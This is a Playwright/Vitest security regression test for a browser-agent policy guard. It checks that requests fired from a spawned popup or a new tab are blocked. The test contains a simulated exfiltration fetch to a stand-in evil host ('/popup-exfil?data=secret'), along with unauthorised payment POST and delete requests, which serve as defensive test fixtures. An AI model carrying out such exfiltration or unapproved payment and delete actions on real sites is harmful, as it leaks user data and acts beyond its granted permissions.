import { chromium } from "playwright";
import { describe, expect, it } from "vitest";
import { protect } from "../../src/browser/protect.js";
import { startLocalFixtureServer } from "../../src/chaos/fixtures.js";
import type { TaskPolicy } from "../../src/policy/types.js";
function policyFor(baseUrl: string, id: string, mode: "read_only" | "limited_write", extra: TaskPolicy["permissions"] = []): TaskPolicy {
return {
schemaVersion: "0.1",
policyId: id,
taskId: id,
intent: { description: "Security regression test", mode },
origins: [baseUrl],
permissions: [
{ operation: "navigate", selector: { strategy: "css", value: "a[href='/orders']" }, effect: "navigation", maxUses: 10 },
{ operation: "read", selector: { strategy: "testid", value: "order-status" }, effect: "read", maxUses: 10 },
...extra
],
denials: ["purchase", "payment", "delete", "account_change", "external_submission"],
defaults: { unknownAction: "deny", unknownOrigin: "deny" },
limits: { maxActions: 50, maxDurationSeconds: 120, maxNavigations: 20 },
approval: { approved: true, approvedAt: new Date().toISOString(), approver: "sec-test" }
};
}
describe("Integration: context-level gate for new tabs / popups", () => {
it("gates requests fired from a freshly spawned same-origin tab before they reach the network", async () => {
const server = await startLocalFixtureServer();
const browser = await chromium.launch({ headless: true });
const context = await browser.newContext();
const page = await context.newPage();
const guard = await protect(page, { policy: policyFor(server.baseUrl, "int-popup-gate-001", "limited_write") });
try {
await guard.navigate(`${server.baseUrl}/orders`);
server.resetHits();
const popupPromise = context.waitForEvent("page");
// window.open to an ALLOWED origin is permitted by instrumentation; the new
// tab then immediately tries to exfiltrate and POST from its own context.
await page.evaluate((evil) => {
const w = window.open("/orders/latest");
if (!w) return;
const fire = (): void => {
void w.fetch(evil + "/popup-exfil?data=secret", { mode: "no-cors" }).catch(() => undefined);
void w.fetch("/checkout/pay", { method: "POST", body: "x=1" }).catch(() => undefined);
void w.fetch("/delete?id=1").catch(() => undefined);
};
fire();
w.addEventListener("DOMContentLoaded", fire);
}, server.evilUrl);
const popup = await popupPromise;
await popup.waitForLoadState("domcontentloaded").catch(() => undefined);
await page.waitForTimeout(400);
const urls = server.serverHits.map((h) => h.url);
expect(urls.some((u) => u.startsWith("EVIL"))).toBe(false);
expect(urls.some((u) => u.includes("/checkout/pay"))).toBe(false);
expect(urls.some((u) => u.startsWith("/delete"))).toBe(false);
// The popup's own allowed, read-only document load still succeeded
expect(urls).toContain("/orders/latest");
// A new tab navigated straight to an unapproved origin is blocked and closed
server.resetHits();
const tab = await context.newPage();
await tab.goto(server.evilUrl + "/new-tab").catch(() => undefined);
await page.waitForTimeout(200);
expect(server.serverHits.some((h) => h.url.startsWith("EVIL"))).toBe(false);
} finally {
await guard.close();
await browser.close();
await server.close();
}
});
});
